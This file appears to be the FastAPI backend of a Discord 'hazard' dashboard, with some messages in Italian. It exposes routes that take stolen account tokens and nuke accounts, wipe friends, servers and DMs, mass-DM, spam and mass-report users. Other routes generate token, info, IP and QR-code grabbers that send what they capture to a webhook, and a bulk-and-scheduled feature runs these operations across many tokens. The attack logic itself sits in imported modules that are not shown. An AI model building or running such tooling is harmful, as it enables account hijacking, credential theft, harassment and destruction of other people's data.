from fastapi import FastAPI, APIRouter, BackgroundTasks, HTTPException
from dotenv import load_dotenv
from starlette.middleware.cors import CORSMiddleware
from motor.motor_asyncio import AsyncIOMotorClient
import os
import logging
from pathlib import Path
from pydantic import BaseModel, Field, ConfigDict
from typing import List, Optional
import uuid
from datetime import datetime, timezone
import asyncio

from discord_bot_service import discord_bot_service
from hazard_service import hazard_service
from grabber import hazard_grabber


ROOT_DIR = Path(__file__).parent
load_dotenv(ROOT_DIR / '.env')

# MongoDB connection
mongo_url = os.environ['MONGO_URL']
client = AsyncIOMotorClient(mongo_url)
db = client[os.environ['DB_NAME']]

# Create the main app without a prefix
app = FastAPI()

# Create a router with the /api prefix
api_router = APIRouter(prefix="/api")


# Define Models
class StatusCheck(BaseModel):
    model_config = ConfigDict(extra="ignore")
    
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    client_name: str
    timestamp: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))

class StatusCheckCreate(BaseModel):
    client_name: str

# Discord Bot Models
class BotConfig(BaseModel):
    token: str
    channel_name: str = "testata"
    channel_count: int = 50
    reminder_message: str = "⚠️ **TESTATA REMINDER** ⚠️"

class BotStatus(BaseModel):
    is_running: bool
    config: dict

# Hazard Models
class NukeAccountRequest(BaseModel):
    token: str
    server_name: str
    message: str

class UnfriendRequest(BaseModel):
    token: str

class DeleteServersRequest(BaseModel):
    token: str

class SpamServersRequest(BaseModel):
    token: str
    server_name: str
    count: int

class DeleteDMsRequest(BaseModel):
    token: str

class MassDMRequest(BaseModel):
    token: str
    message: str

class SeizureModeRequest(BaseModel):
    token: str
    duration: int = 60

class AccountInfoRequest(BaseModel):
    token: str

class TokenLoginRequest(BaseModel):
    token: str

class BlockFriendsRequest(BaseModel):
    token: str

class ProfileChangerRequest(BaseModel):
    token: str
    bio: Optional[str] = None
    display_name: Optional[str] = None

class TokenDisableRequest(BaseModel):
    token: str

class TokenGrabberRequest(BaseModel):
    webhook: str
    filename: str = "grabber"

class QRGrabberRequest(BaseModel):
    webhook: str

class MassReportRequest(BaseModel):
    token: str
    user_id: str
    guild_id: str
    channel_id: str
    message_id: str
    reason: str

class GroupChatSpamRequest(BaseModel):
    token: str
    group_id: str
    message: str
    count: int

class WebhookDestroyerRequest(BaseModel):
    webhook: str
    message: str
    count: int = 100

class ThemeConfig(BaseModel):
    theme: str

# New Models for Enhanced Features
class OperationLog(BaseModel):
    model_config = ConfigDict(extra="ignore")
    
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    operation_type: str
    token_masked: str
    status: str  # success, failed
    details: dict
    timestamp: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))

class BulkOperationRequest(BaseModel):
    tokens: List[str]
    operation_type: str  # unfriend-all, delete-servers, block-friends
    
class ScheduledTask(BaseModel):
    model_config = ConfigDict(extra="ignore")
    
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    task_type: str
    token: str
    parameters: dict
    scheduled_time: datetime
    status: str = "pending"  # pending, completed, failed
    created_at: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))

class ScheduledTaskCreate(BaseModel):
    task_type: str
    token: str
    parameters: dict
    scheduled_time: str  # ISO format

# Grabber Models
class TokenGrabberCreateRequest(BaseModel):
    webhook: str
    filename: str = "token_grabber"
    output_type: str = "py"  # py, exe, or both

class IPGrabberCreateRequest(BaseModel):
    webhook: str
    grab_type: str = "html"  # html, url, or both

class InfoGrabberCreateRequest(BaseModel):
    webhook: str
    filename: str = "info_grabber"
    output_type: str = "py"  # py, exe, or both

class QRGrabberCreateRequest(BaseModel):
    webhook: str

# Basic routes
@api_router.get("/")
async def root():
    return {"message": "Discord Bot Dashboard API"}

@api_router.post("/status", response_model=StatusCheck)
async def create_status_check(input: StatusCheckCreate):
    status_dict = input.model_dump()
    status_obj = StatusCheck(**status_dict)
    
    doc = status_obj.model_dump()
    doc['timestamp'] = doc['timestamp'].isoformat()
    
    _ = await db.status_checks.insert_one(doc)
    return status_obj

@api_router.get("/status", response_model=List[StatusCheck])
async def get_status_checks():
    status_checks = await db.status_checks.find({}, {"_id": 0}).to_list(1000)
    
    for check in status_checks:
        if isinstance(check['timestamp'], str):
            check['timestamp'] = datetime.fromisoformat(check['timestamp'])
    
    return status_checks

# Discord Bot Routes
@api_router.post("/bot/start")
async def start_bot(config: BotConfig, background_tasks: BackgroundTasks):
    """Start Discord bot"""
    if discord_bot_service.is_running:
        raise HTTPException(status_code=400, detail="Bot già in esecuzione")
    
    async def run_bot():
        try:
            await discord_bot_service.start(
                config.token,
                config.channel_name,
                config.channel_count,
                config.reminder_message
            )
        except Exception as e:
            print(f"Errore bot: {e}")
    
    background_tasks.add_task(run_bot)
    return {"message": "Bot avviato", "success": True}

@api_router.post("/bot/stop")
async def stop_bot():
    """Stop Discord bot"""
    if not discord_bot_service.is_running:
        raise HTTPException(status_code=400, detail="Bot non in esecuzione")
    
    await discord_bot_service.stop()
    return {"message": "Bot fermato", "success": True}

@api_router.get("/bot/status", response_model=BotStatus)
async def get_bot_status():
    """Get bot status"""
    return discord_bot_service.get_status()

# Hazard Routes
@api_router.post("/hazard/nuke-account")
async def nuke_account(request: NukeAccountRequest, background_tasks: BackgroundTasks):
    """Nuke Discord account"""
    operation_id = f"nuke_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.nuke_account, request.token, request.server_name, request.message, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/unfriend-all")
async def unfriend_all(request: UnfriendRequest, background_tasks: BackgroundTasks):
    """Unfriend all friends"""
    operation_id = f"unfriend_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.unfriend_all, request.token, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/delete-leave-servers")
async def delete_leave_servers(request: DeleteServersRequest, background_tasks: BackgroundTasks):
    """Delete and leave all servers"""
    operation_id = f"delete_servers_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.delete_leave_servers, request.token, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/spam-create-servers")
async def spam_create_servers(request: SpamServersRequest, background_tasks: BackgroundTasks):
    """Spam create new servers"""
    operation_id = f"spam_servers_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.spam_create_servers, request.token, request.server_name, request.count, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/delete-dms")
async def delete_dms(request: DeleteDMsRequest, background_tasks: BackgroundTasks):
    """Delete all DM history"""
    operation_id = f"delete_dms_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.delete_dms, request.token, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/mass-dm")
async def mass_dm(request: MassDMRequest, background_tasks: BackgroundTasks):
    """Send mass DMs"""
    operation_id = f"mass_dm_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.mass_dm, request.token, request.message, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/seizure-mode")
async def seizure_mode(request: SeizureModeRequest):
    """Enable seizure mode"""
    result = await hazard_service.seizure_mode(request.token, request.duration)
    return result

@api_router.post("/hazard/account-info")
async def account_info(request: AccountInfoRequest):
    """Get account information"""
    result = await hazard_service.get_account_info(request.token)
    return result

@api_router.post("/hazard/token-login")
async def token_login(request: TokenLoginRequest):
    """Login to account"""
    result = await hazard_service.token_login(request.token)
    return result

@api_router.post("/hazard/block-friends")
async def block_friends(request: BlockFriendsRequest, background_tasks: BackgroundTasks):
    """Block all friends"""
    operation_id = f"block_friends_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.block_friends, request.token, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/profile-changer")
async def profile_changer(request: ProfileChangerRequest, background_tasks: BackgroundTasks):
    """Change profile settings"""
    operation_id = f"profile_changer_{datetime.now(timezone.utc).timestamp()}"
    background_tasks.add_task(hazard_service.profile_changer, request.token, request.bio, request.display_name, operation_id)
    return {"success": True, "operation_id": operation_id, "message": "Operation started"}

@api_router.post("/hazard/token-disable")
async def token_disable(request: TokenDisableRequest):
    """Disable token"""
    result = await hazard_service.disable_token(request.token)
    return result

@api_router.post("/hazard/create-token-grabber")
async def create_token_grabber(request: TokenGrabberRequest):
    """Create token grabber"""
    result = await hazard_service.create_token_grabber(request.webhook, request.filename)
    return result

@api_router.post("/hazard/qr-grabber")
async def qr_grabber(request: QRGrabberRequest):
    """QR Code grabber"""
    result = await hazard_service.qr_grabber(request.webhook)
    return result

@api_router.post("/hazard/mass-report")
async def mass_report(request: MassReportRequest):
    """Mass report"""
    result = await hazard_service.mass_report(
        request.token, request.user_id, request.guild_id,
        request.channel_id, request.message_id, request.reason
    )
    return result

@api_router.post("/hazard/groupchat-spam")
async def groupchat_spam(request: GroupChatSpamRequest):
    """Groupchat spammer"""
    result = await hazard_service.groupchat_spammer(request.token, request.group_id, request.message, request.count)
    return result

@api_router.post("/hazard/webhook-destroyer")
async def webhook_destroyer(request: WebhookDestroyerRequest):
    """Webhook destroyer"""
    result = await hazard_service.webhook_destroyer(request.webhook, request.message, request.count)
    return result

# Hazard Operation Control
@api_router.get("/hazard/operation/{operation_id}")
async def get_operation_status(operation_id: str):
    """Get status of a running operation"""
    status = hazard_service.get_operation_status(operation_id)
    if status:
        return {"success": True, "status": status}
    return {"success": False, "error": "Operation not found"}

@api_router.post("/hazard/operation/{operation_id}/stop")
async def stop_operation(operation_id: str):
    """Stop a running operation"""
    result = hazard_service.stop_operation(operation_id)
    return result

@api_router.get("/hazard/operations/active")
async def get_active_operations():
    """Get all active operations"""
    return {"success": True, "operations": hazard_service.running_operations}

# Theme management
@api_router.post("/theme/set")
async def set_theme(config: ThemeConfig):
    """Set dashboard theme"""
    theme_file = os.path.join(ROOT_DIR, ".dashboard_theme")
    with open(theme_file, 'w') as f:
        f.write(config.theme)
    return {"success": True, "theme": config.theme}

@api_router.get("/theme/get")
async def get_theme():
    """Get current theme"""
    theme_file = os.path.join(ROOT_DIR, ".dashboard_theme")
    if os.path.exists(theme_file):
        with open(theme_file, 'r') as f:
            theme = f.read().strip()
    else:
        theme = "hazardous"
    return {"theme": theme}

# Operation Logs
@api_router.post("/logs/operation")
async def log_operation(operation: OperationLog):
    """Log an operation"""
    doc = operation.model_dump()
    doc['timestamp'] = doc['timestamp'].isoformat()
    await db.operation_logs.insert_one(doc)
    return {"success": True, "id": operation.id}

@api_router.get("/logs/operations")
async def get_operation_logs(limit: int = 50):
    """Get recent operation logs"""
    logs = await db.operation_logs.find({}, {"_id": 0}).sort("timestamp", -1).limit(limit).to_list(limit)
    for log in logs:
        if isinstance(log.get('timestamp'), str):
            log['timestamp'] = datetime.fromisoformat(log['timestamp'])
    return {"logs": logs}

@api_router.get("/logs/stats")
async def get_operation_stats():
    """Get operation statistics"""
    total = await db.operation_logs.count_documents({})
    success = await db.operation_logs.count_documents({"status": "success"})
    failed = await db.operation_logs.count_documents({"status": "failed"})
    
    # Get operations by type
    pipeline = [
        {"$group": {"_id": "$operation_type", "count": {"$sum": 1}}},
        {"$sort": {"count": -1}}
    ]
    by_type = await db.operation_logs.aggregate(pipeline).to_list(100)
    
    return {
        "total_operations": total,
        "successful": success,
        "failed": failed,
        "by_type": by_type
    }

# Bulk Operations
@api_router.post("/bulk/execute")
async def execute_bulk_operation(request: BulkOperationRequest, background_tasks: BackgroundTasks):
    """Execute bulk operations on multiple tokens"""
    async def process_bulk():
        results = []
        endpoint_map = {
            "unfriend-all": "/hazard/unfriend-all",
            "delete-servers": "/hazard/delete-leave-servers",
            "block-friends": "/hazard/block-friends"
        }
        
        if request.operation_type not in endpoint_map:
            return {"success": False, "error": "Invalid operation type"}
        
        for token in request.tokens:
            result = None
            if request.operation_type == "unfriend-all":
                result = await hazard_service.unfriend_all(token)
            elif request.operation_type == "delete-servers":
                result = await hazard_service.delete_leave_servers(token)
            elif request.operation_type == "block-friends":
                result = await hazard_service.block_friends(token)
            
            # Log operation
            masked_token = token[:10] + "..." + token[-10:] if len(token) > 20 else token[:5] + "..."
            log_entry = OperationLog(
                operation_type=f"bulk_{request.operation_type}",
                token_masked=masked_token,
                status="success" if result.get('success') else "failed",
                details=result
            )
            await log_operation(log_entry)
            results.append(result)
            await asyncio.sleep(1)  # Rate limiting
        
        return {"success": True, "results": results}
    
    background_tasks.add_task(process_bulk)
    return {"success": True, "message": "Bulk operation started", "tokens_count": len(request.tokens)}

# Scheduled Tasks
@api_router.post("/scheduled/create")
async def create_scheduled_task(task: ScheduledTaskCreate):
    """Create a scheduled task"""
    scheduled_time = datetime.fromisoformat(task.scheduled_time)
    
    task_obj = ScheduledTask(
        task_type=task.task_type,
        token=task.token,
        parameters=task.parameters,
        scheduled_time=scheduled_time
    )
    
    doc = task_obj.model_dump()
    doc['scheduled_time'] = doc['scheduled_time'].isoformat()
    doc['created_at'] = doc['created_at'].isoformat()
    
    await db.scheduled_tasks.insert_one(doc)
    return {"success": True, "task_id": task_obj.id}

@api_router.get("/scheduled/tasks")
async def get_scheduled_tasks(status: Optional[str] = None):
    """Get scheduled tasks"""
    query = {"status": status} if status else {}
    tasks = await db.scheduled_tasks.find(query, {"_id": 0}).sort("scheduled_time", 1).to_list(100)
    
    for task in tasks:
        if isinstance(task.get('scheduled_time'), str):
            task['scheduled_time'] = datetime.fromisoformat(task['scheduled_time'])
        if isinstance(task.get('created_at'), str):
            task['created_at'] = datetime.fromisoformat(task['created_at'])
    
    return {"tasks": tasks}

@api_router.delete("/scheduled/task/{task_id}")
async def delete_scheduled_task(task_id: str):
    """Delete a scheduled task"""
    result = await db.scheduled_tasks.delete_one({"id": task_id})
    if result.deleted_count > 0:
        return {"success": True, "message": "Task deleted"}
    return {"success": False, "error": "Task not found"}

# Dashboard Statistics
@api_router.get("/dashboard/stats")
async def get_dashboard_stats():
    """Get dashboard statistics"""
    bot_status = discord_bot_service.get_status()
    operation_stats = await get_operation_stats()
    
    # Get recent activity
    recent_logs = await db.operation_logs.find({}, {"_id": 0}).sort("timestamp", -1).limit(10).to_list(10)
    
    # Count scheduled tasks
    pending_tasks = await db.scheduled_tasks.count_documents({"status": "pending"})
    
    return {
        "bot_running": bot_status.get("is_running", False),
        "total_operations": operation_stats.get("total_operations", 0),
        "successful_operations": operation_stats.get("successful", 0),
        "failed_operations": operation_stats.get("failed", 0),
        "pending_scheduled_tasks": pending_tasks,
        "recent_activity": recent_logs
    }

# Grabber Routes
@api_router.post("/grabber/token-grabber")
async def create_token_grabber_endpoint(request: TokenGrabberCreateRequest):
    """Create token grabber (Python or EXE)"""
    result = await hazard_grabber.create_token_grabber(
        request.webhook,
        request.filename,
        request.output_type
    )
    return result

@api_router.post("/grabber/ip-grabber")
async def create_ip_grabber_endpoint(request: IPGrabberCreateRequest):
    """Create IP grabber (HTML or URL)"""
    result = await hazard_grabber.create_ip_grabber(
        request.webhook,
        request.grab_type
    )
    return result

@api_router.post("/grabber/info-grabber")
async def create_info_grabber_endpoint(request: InfoGrabberCreateRequest):
    """Create information grabber (Python or EXE)"""
    result = await hazard_grabber.create_info_grabber(
        request.webhook,
        request.filename,
        request.output_type
    )
    return result

@api_router.post("/grabber/qr-grabber")
async def create_qr_grabber_endpoint(request: QRGrabberCreateRequest):
    """Create QR code grabber"""
    result = await hazard_grabber.create_qr_grabber(request.webhook)
    return result

# Include the router in the main app
app.include_router(api_router)

app.add_middleware(
    CORSMiddleware,
    allow_credentials=True,
    allow_origins=os.environ.get('CORS_ORIGINS', '*').split(','),
    allow_methods=["*"],
    allow_headers=["*"],
)

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

@app.on_event("shutdown")
async def shutdown_db_client():
    client.close()